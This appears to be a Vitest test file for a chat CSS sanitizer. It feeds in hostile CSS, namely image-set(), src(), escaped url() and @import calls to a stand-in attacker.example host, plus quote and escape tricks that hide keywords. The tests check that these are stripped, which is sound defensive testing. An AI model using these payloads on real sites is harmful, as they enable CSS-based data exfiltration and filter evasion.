import { describe, expect, it } from "vitest";
import { scopeChatCss, stripDangerousCss } from "./chat-css";

describe("chat-css sanitization and scoping", () => {
  it("neutralizes image-set() and src() external URLs alongside url()", () => {
    const out = stripDangerousCss(
      '.x { background-image: image-set("https://attacker.example/exfil" 1x); src: src("https://attacker.example/f"); }',
    );
    expect(out).not.toContain("attacker.example");
    expect(out).toContain("about:invalid");
  });

  it("does not let unclosed quotes across newlines hide CSS keyword escapes", () => {
    const payload = [
      "a {",
      '  --a: "',
      "  ; background: \\75rl('https://attacker.example/leak'); po\\73ition: fixed; --\\62 ackground: red; !\\69mportant;",
      '  --b: "',
      "}",
    ].join("\n");
    const scoped = scopeChatCss(payload, ".mari-card-css");
    expect(scoped).not.toContain("attacker.example");
    expect(scoped).not.toMatch(/position\s*:\s*fixed/i);
    expect(scoped).not.toMatch(/--background\s*:/i);
    expect(scoped).not.toMatch(/!important/i);
  });

  it("strips @import without trailing semicolon or space", () => {
    expect(stripDangerousCss('@import "https://attacker.example/evil.css"')).toBe("");
    expect(stripDangerousCss('@import"https://attacker.example/evil.css";')).toBe("");
  });

  it("keeps rules scoped when strings contain braces or stray closing braces appear", () => {
    const scoped = scopeChatCss('a { --x: "{"; } body { background: red; } }', ".mari-card-css");
    expect(scoped).toContain(".mari-card-css a");
    expect(scoped).toContain(".mari-card-css {");
    expect(scoped).not.toMatch(/(?:^|\n)\s*body\s*\{/);
  });
});
